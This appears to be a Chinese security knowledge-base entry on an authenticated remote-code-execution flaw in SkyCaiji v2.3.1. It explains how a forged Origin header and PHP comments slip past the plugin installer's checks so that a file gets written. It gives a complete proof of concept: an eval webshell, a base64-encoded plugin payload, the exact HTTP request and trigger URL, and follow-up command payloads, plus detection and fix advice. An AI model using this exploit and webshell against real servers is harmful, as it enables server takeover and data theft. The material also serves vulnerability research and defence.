---
id: web-php-rce-skycaiji-installplugin-origin-whitelist-write-eval
title: 蓝天采集器 v2.3.1 后台 installPlugin 任意 PHP 文件写入：伪造 Origin 过白名单 + 注释隐藏命名空间/类名绕过校验后 eval 执行
type: scenario
domain: web
path: web/php/rce
technique: skycaiji-installplugin-origin-whitelist-comment-write-php-eval
tags:
- php
- skycaiji
- cms
- arbitrary-file-write
- origin-bypass
- header-trust
- regex-bypass
- webshell
- rce
cve: []
severity: high
confidence: high
affected_versions: 蓝天采集器 v2.3.1
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1004
  verified_at: '2026-11-22T03:53:51+08:00'
  notes: 已对照原文及全部 14 张图核对：installPlugin 入口、_checkOrigin 的 isAjax 前提与 HTTP_ORIGIN/allow_origins 白名单及 Provider enable 分支、plugin base64+json、addCms 三个正则（app ^([A-Z][a-z0-9]*){3}$、namespace plugin\release、class 同名）、write_dir_file 写入 /plugin/release/cms/AaAaAa.php、注释包裹 namespace/class 后 @eval($_GET[a])、releaseCms&app=AaAaAa&a=phpinfo() 执行均与截图逐字一致；图 01 确认 SkyCaiji V2.3.1。affected_versions 初稿蓝天采集器 v2.3.1 与原文一致未改动。dedup 候选均为其他产品后台写文件/eval 卡（new），无重复；无 sources/source_url/作者/文章 ID；path web/php/rce 与 domain 一致。
url: /docs/web/php/rce/web-php-rce-skycaiji-installplugin-origin-whitelist-write-eval/
draft: false
kb_aliases:
- 蓝天采集器 getshell
- Skycaiji 2.3.1 RCE
- skycaiji installPlugin
- releaseCms eval
- 插件安装任意文件写入
- HTTP_ORIGIN 白名单绕过
---

## 一句话结论

蓝天采集器 v2.3.1 的后台插件安装接口 `/index.php?s=/Admin/Store/installPlugin` 存在两步可绕过的防护：`_checkOrigin()` 只把客户端可伪造的 `HTTP_ORIGIN` 请求头与 `allow_origins` 白名单（`http://www.skycaiji.com`）比较，加一个同名 Origin 头即可通过；随后 `plugin` 参数经 Base64+JSON 解码进入 `ReleaseApp::addCms()`，用三个正则校验 app 名、命名空间和类名，但正则只匹配原始字符串中的片段，攻击者把要求的 `namespace`/`class` 写进块注释、在注释外放 `@eval($_GET['a']);`，即可通过校验并由 `write_dir_file()` 写到 `/plugin/release/cms/AaAaAa.php`；再访问后台 `Develop/releaseCms&app=AaAaAa&a=phpinfo();` 触发文件加载与 eval，完成任意 PHP 代码执行。

## 原理

- **Origin 校验形同虚设**：`Store::installPluginAction()` 首先调用 `_checkOrigin()`；该函数要求请求是 AJAX（`request()->isAjax()`），然后取 `$_SERVER['HTTP_ORIGIN']` 转小写、去掉尾部 `/`，与配置 `allow_origins` 比较（默认 `http://www.skycaiji.com`、`https://www.skycaiji.com`），或去数据库 `Provider` 表按 `domain` 查找且 `enable=1`。Origin 是客户端完全可控的请求头，攻击者在请求中加 `Origin: http://www.skycaiji.com` 即满足白名单；这不是认证，绕过成本为零。
- **插件数据的处理**：`$plugin = json_decode(base64_decode(input('post.plugin')), true)`，再交给 `_installPlugin($plugin)`。`type=='release'` 时进入 `addCms($plugin)`（`/SkycaijiApp/admin/model/ReleaseApp.php`）。
- **三个正则校验的盲区**：`addCms` 依次校验
  1. `$cms['app']` 符合命名规范——用纯字母的 `AaAaAa` 即可通过；
  2. `$code` 中存在命名空间——写法参照 `/plugin/release/cms/BaseCms.php` 使用 `namespace plugin\release\cms;`；
  3. `$code` 中存在与 app 同名的类——写 `class AaAaAa{`。
  这三个校验都是对 `$code` 字符串做正则匹配，并不要求这些声明在语法上有效、也没有禁止注释。
- **写入路径**：校验通过后执行 `write_dir_file($cmsAppPath.'/cms/'.ucfirst($cms['app']).'.php', $code)`，`$cmsAppPath = config('plugin_path').'/release'`，最终落地为 `/plugin/release/cms/AaAaAa.php`，文件内容完全由 `$code` 控制。
- **注释绕过**：把 `namespace` 与 `class` 声明整体包进 `/* ... */` 块注释，正则仍能在字符串中找到 `namespace plugin\release\cms;` 和 `class AaAaAa{` 从而通过；PHP 解析时这些声明被注释掉，真正执行的只有注释后的 `@eval($_GET['a']);`。
- **为什么最终能执行**：后台“发布插件”页面的“开发”功能会加载/包含刚才生成的文件（`index.php?s=/admin/Develop/releaseCms&app=AaAaAa&a=<code>`），文件里的 `eval` 直接执行攻击者通过 `a` 参数传入的任意 PHP 代码，phpinfo/命令执行均可。
- **前提**：需要先登录后台（管理员会话）；接口的 Origin 白名单是平台来源校验而非账号鉴权，不能阻止已登录攻击者。默认配置下 `allow_origins` 含官方域名，攻击者只需伪造该头。

## 触发条件

- 目标为蓝天采集器 v2.3.1（其他版本行为可能不同）。
- 攻击者已获得后台管理员会话（弱口令、越权、会话窃取等）。
- `/index.php?s=/Admin/Store/installPlugin` 可访问，插件安装目录 `/plugin/release/cms/` 可写。
- 后台“发布插件/开发”功能可用（`Develop/releaseCms`）。

## 利用步骤

1. 登录后台，访问 `http://target/index.php?s=/Admin/Store/installPlugin`，以 AJAX 方式（`X-Requested-With: XMLHttpRequest`）发起 POST。
2. 添加请求头 `Origin: http://www.skycaiji.com`，绕过 `_checkOrigin()`。
3. POST 参数 `plugin` 为 `base64(json({"app":"AaAaAa","name":"test1","type":"release","module":"test2","code":"<base64(php代码)>"}))`；`code` 内容把 `namespace plugin\release\cms;` 与 `class AaAaAa{ public $release; }` 放进块注释，注释外写 `@eval($_GET[a]);`。
4. 提交后文件写入 `/plugin/release/cms/AaAaAa.php`；访问后台“发布插件 → 开发”，或直接请求 `http://target/index.php?s=/admin/Develop/releaseCms&app=AaAaAa&a=phpinfo();` 验证代码执行。
5. 把 `a` 换成 `system('id');`、文件管理或内存马载荷，进一步控制服务器；清理生成的插件文件。

## PoC

`code` 字段解码前的 PHP 内容（短小 PoC）：

```php
<?php
/*
namespace plugin\release\cms;

class AaAaAa{
	public $release;
}*/
@eval($_GET[a]);
?>
```

构造 `plugin` 的 JSON（`code` 再做一次 Base64）：

```json
{"app":"AaAaAa","name":"test1","type":"release","module":"test2","code":"PD9waHAKLyoKbmFtZXNwYWNlIHBsdWdpblxyZWxlYXNlXGNtczsKCmNsYXNzIEFhQWFBYXsKCXB1YmxpYyAkcmVsZWFzZTsKfSovCkBldmFsKCRfR0VUW2FdKTsKPz4="}
```

请求：

```http
POST /index.php?s=/Admin/Store/installPlugin HTTP/1.1
Host: target
Origin: http://www.skycaiji.com
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

plugin=<base64(上述JSON)>
```

执行：

```text
http://target/index.php?s=/admin/Develop/releaseCms&app=AaAaAa&a=phpinfo();
```

说明：原文在本地 2.3.1 环境实测 `phpinfo()` 执行；仅限授权测试。

## 变体与关联

- 同类「后台插件/模板安装写文件」RCE：[[web-php-bludit-plugin-webhook-downloadfiles-unzip-webshell]]（插件下载解压写 webshell）、[[web-java-component-fastcms-plugin-upload-pf4j-start-rce]]（插件上传加载）。
- 同类「校验字符串片段而非语法」的绕过：把危险声明/关键字藏进注释、字符串或不可达代码，正则命中但解析器不执行；可推广到其他插件市场/模板编辑功能。
- Origin/Referer 白名单被当安全边界的问题：与 [[web-generic-auth-xforwarded-for-ip-whitelist-bypass]] 等一样，客户端可控头不能作为鉴权依据。
- 变体：若 `allow_origins` 被改，可从后台配置或数据库 Provider 表获取当前白名单值再伪造；若写目录不可写，可尝试 `module`/`tpl` 分支写模板文件。

## 检测与防御

- **修复**：插件安装接口应使用服务端会话与 CSRF token 鉴权，不把 Origin/Referer 作为安全校验；对 `$code` 做语法级校验（如 `token_get_all`/AST 检查命名空间与类声明，拒绝注释/额外语句），或只允许安装签名插件包。
- **加固**：插件目录禁止直接执行/包含任意 PHP；后台功能最小权限、二次确认；限制 `Develop/releaseCms` 的调用条件。
- **检测**：`/Admin/Store/installPlugin` 请求出现伪造 `Origin`（与 Host 不符）、`plugin` 参数为高熵 Base64；`/plugin/release/cms/` 下出现新 PHP 文件；随后访问 `Develop/releaseCms` 且 `a` 参数含 `phpinfo`、`system`、`eval`、`assert` 等关键字；Web 日志中后台插件安装与异常 PHP 文件访问的时间关联。
- **响应**：删除异常插件文件，轮换后台凭据，检查是否写入其他 webshell/内存马。
